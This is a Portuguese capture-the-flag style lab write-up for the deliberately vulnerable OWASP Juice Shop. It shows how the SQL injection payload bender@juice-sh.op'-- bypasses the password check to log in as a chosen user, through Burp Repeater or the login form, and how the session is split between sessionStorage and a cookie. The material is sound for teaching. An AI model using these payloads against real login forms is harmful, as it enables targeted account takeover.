---
sidebar_position: 9
title: "Missão 09 — Login Bender: SQLi direcionado"
sidebar_label: "🎯  Missão 09 · Login Bender"
description: "Nono exercício do lab — SQLi com comentário: bender@juice-sh.op'-- comenta a checagem de senha e loga como usuário escolhido — CWE-89, anatomia da sessão (sessionStorage × cookie) e SQLi via formulário"
---

import Tabs from '@theme/Tabs';
import TabItem from '@theme/TabItem';

# Missão 09 — Login Bender: SQLi direcionado

:::note Origem do conteúdo
Exercício prático — evolução da Missão 01: em vez de `' OR 1=1--` (entra como qualquer um), usar `'--` para comentar a checagem de senha e entrar como **um usuário específico**.
:::

## Objetivo

Logar como **Bender** (`bender@juice-sh.op`) sem saber a senha dele — comentando a parte da query que a verifica.

**Conceitos envolvidos:** SQLi com comment (`--`), [CWE-89](https://cwe.mitre.org/data/definitions/89.html), OWASP **A03 — Injection**, autenticação × identidade, anatomia da sessão (sessionStorage × cookie).

## A técnica

A query do login:

```sql
SELECT * FROM Users WHERE email = 'INPUT' AND password = 'SENHA'
```

Com `bender@juice-sh.op'--` no e-mail:

```sql
SELECT * FROM Users WHERE email = 'bender@juice-sh.op'--' AND password = 'x'
                                                      ↑
                                   tudo depois é comentário — senha nunca é checada
```

## Passo a passo

### Caminho A — Repeater (investigação)

1. Burp → history → `POST /rest/user/login` → **Send to Repeater**
2. Body:

```json title="Aponte o alvo, comente o resto"
{"email": "bender@juice-sh.op'--", "password": "x"}
```

3. **Send** → `200` com `authentication.token` e `"umail":"bender@juice-sh.op"` → desafio resolvido na hora

### Caminho B — Formulário (o jeito "de verdade")

1. Logout → tela de login
2. Campo e-mail: `bender@juice-sh.op'--` · senha: qualquer coisa
3. **Login** → o app recebe o JWT e grava **toda** a sessão sozinho — menu Account mostra `bender@juice-sh.op` de primeira

## A curva da sessão — sessionStorage × cookie

Ao "vestir" o token manualmente, descobrimos que o app fragmenta a sessão:

| Onde | Quem lê | Pra quê |
|---|---|---|
| `sessionStorage` (`token`, `bid`, `umail`) | Frontend Angular | menu, header `Authorization` |
| **Cookie** `token` | Servidor (páginas SSR como `/profile`) | identificar server-side |

⚠️ `sessionStorage` é **por aba** — setar no Console de uma aba não vale pra outra.

Sem o cookie: `GET /profile` → `500 Blocked illegal activity` — fail-closed correto, e o stack trace vazando `routes/userProfile.js` é info disclosure (mesmo bug do desafio *Error Handling*).

```js title="Vestindo a sessão manual — as TRÊS chaves + cookie"
sessionStorage.setItem('token', 'JWT')
sessionStorage.setItem('bid', '3')
sessionStorage.setItem('umail', 'bender@juice-sh.op')
// e o cookie 'token' em Application → Cookies (ou login pelo form)
```

## M01 × M09

| | Missão 01 | Missão 09 |
|---|---|---|
| Payload | `' OR 1=1--` | `bender@juice-sh.op'--` |
| Efeito | "entre como qualquer um" | "entre como **quem eu escolhi**" |
| Risco | acesso genérico | **identidade direcionada** — atacante mira a vítima |

## O que anotar depois

- [ ] `--` comenta o resto da query — payload canônico de auth bypass
- [ ] SQLi no formulário funciona igual ao Repeater — a injeção é server-side
- [ ] Sessão em dois lugares (storage × cookie) — por que "vestir" token à mão pode falhar
- [ ] Variação: `Login Jim` (`jim@juice-sh.op'--`) — mesma técnica, outro alvo

## Referências oficiais

- [CWE-89 — SQL Injection](https://cwe.mitre.org/data/definitions/89.html)
- [OWASP Top 10 — A03 Injection](https://owasp.org/Top10/A03_2021-Injection/)
- [PortSwigger — SQL injection (bypass)](https://portswigger.net/web-security/sql-injection)
- [Pwning the Juice Shop — soluções](https://pwning.owasp-juice.shop/companion-guide/latest/appendix/solutions.html)
